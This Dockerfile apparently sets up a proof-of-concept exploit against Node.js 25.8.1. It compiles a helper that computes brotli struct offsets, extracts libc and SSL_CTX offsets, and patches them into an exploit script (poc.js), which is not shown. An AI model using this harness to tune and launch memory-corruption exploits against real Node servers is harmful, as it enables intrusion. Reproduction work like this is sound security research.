FROM node:25.8.1

RUN apt-get update && apt-get install -y --no-install-recommends \
    gcc libc6-dev bash coreutils binutils \
    && rm -rf /var/lib/apt/lists/*

WORKDIR /exploit

# Copy brotli headers for offset calculation
COPY deps/brotli/c/include/ /brotli-headers/include/
COPY deps/brotli/c/common/  /brotli-headers/common/
COPY deps/brotli/c/enc/     /brotli-headers/enc/

# Copy exploit files
COPY . /exploit/

# Generate brotli struct offsets for this node version
RUN gcc -I /brotli-headers/include -I /brotli-headers -I /brotli-headers/enc \
    /exploit/calc-offsets.c -o /exploit/calc-offsets \
    && /exploit/calc-offsets > /exploit/offsets.json \
    && echo "=== offsets.json ===" && cat /exploit/offsets.json

# Extract libc + SSL_CTX offsets for this platform
RUN bash /exploit/extract-offsets.sh > /exploit/libc-offsets.json \
    && echo "=== libc-offsets.json ===" && cat /exploit/libc-offsets.json

# Inline all offsets into the exploit script
RUN node -e " \
  const B = JSON.parse(require('fs').readFileSync('/exploit/offsets.json','utf8')); \
  const L = JSON.parse(require('fs').readFileSync('/exploit/libc-offsets.json','utf8')); \
  let js = require('fs').readFileSync('/exploit/poc.js','utf8'); \
  js = js.replace('__OFFSETS_PLACEHOLDER__', JSON.stringify(B)); \
  js = js.replace('__LIBC_OFFSETS_PLACEHOLDER__', JSON.stringify(L)); \
  require('fs').writeFileSync('/exploit/poc.js', js); \
"

RUN chmod +x /exploit/run.sh

CMD ["bash", "/exploit/run.sh"]
